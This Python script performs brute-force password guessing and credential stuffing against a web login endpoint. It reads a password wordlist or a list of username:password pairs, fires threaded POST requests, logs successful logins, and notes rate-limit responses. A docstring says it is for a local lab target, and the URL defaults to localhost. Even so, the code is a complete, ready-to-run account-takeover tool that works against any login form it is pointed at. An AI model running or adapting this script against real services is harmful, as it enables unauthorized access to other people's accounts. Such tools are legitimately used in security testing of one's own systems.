#!/usr/bin/env python3
"""
brute_force_attack.py

Simple brute-force / credential stuffing script for testing the target.
- Use only against your local lab target.
- Supports single username + password list, or username:password pairs.
"""

import requests
import argparse
import time
from concurrent.futures import ThreadPoolExecutor, as_completed

def try_login(url: str, username: str, password: str, timeout: float = 5.0) -> dict:
    try:
        resp = requests.post(url, json={"username": username, "password": password}, timeout=timeout)
        return {"username": username, "password": password, "status_code": resp.status_code, "json": resp.json()}
    except Exception as e:
        return {"username": username, "password": password, "error": str(e)}

def load_passwords(path: str):
    with open(path, "r", encoding="utf-8", errors="ignore") as f:
        for line in f:
            p = line.strip()
            if p:
                yield p

def load_pairs(path: str):
    """Load username:password pairs (one per line)"""
    with open(path, "r", encoding="utf-8", errors="ignore") as f:
        for line in f:
            s = line.strip()
            if not s:
                continue
            if ":" in s:
                u, p = s.split(":", 1)
                yield u.strip(), p.strip()
            else:
                # fallback: treat the line as username and empty password
                yield s, ""

def main():
    parser = argparse.ArgumentParser(description="Brute-force attack script for local testing")
    parser.add_argument("--url", default="http://127.0.0.1:5000/login", help="Target login URL")
    parser.add_argument("--username", help="Single username to target (used with --wordlist)")
    parser.add_argument("--wordlist", help="Password list (one password per line)")
    parser.add_argument("--pairs", help="File containing username:password pairs to try (one per line)")
    parser.add_argument("--threads", type=int, default=10, help="Concurrency")
    parser.add_argument("--delay", type=float, default=0.0, help="Delay between requests in seconds (per worker)")
    args = parser.parse_args()

    attempts = []
    if args.pairs:
        attempts = list(load_pairs(args.pairs))
    elif args.username and args.wordlist:
        attempts = [(args.username, p) for p in load_passwords(args.wordlist)]
    else:
        print("Provide either --pairs or (--username and --wordlist)")
        return

    print(f"[+] Total attempts to try: {len(attempts)} (threads={args.threads})")

    successes = []
    with ThreadPoolExecutor(max_workers=args.threads) as exe:
        futures = []
        for (u, p) in attempts:
            futures.append(exe.submit(try_login, args.url, u, p))
            if args.delay:
                time.sleep(args.delay)
        for fut in as_completed(futures):
            res = fut.result()
            # basic handling
            if "error" in res:
                print(f"[!] Error for {res['username']}:{res['password']} -> {res['error']}")
                continue
            code = res.get("status_code", 0)
            if code == 200 and res.get("json", {}).get("ok"):
                print(f"[+] SUCCESS {res['username']}:{res['password']}")
                successes.append(res)
            elif code == 429:
                print(f"[-] RATE/LIMIT for {res['username']}:{res['password']} -> {res['json'].get('message') if res.get('json') else ''}")
            else:
                # failed attempt
                print(f"[-] FAIL {res['username']}:{res['password']} (status {code})")

    print(f"[+] Done. Successes: {len(successes)}")
    for s in successes:
        print("    -", s)

if __name__ == "__main__":
    main()
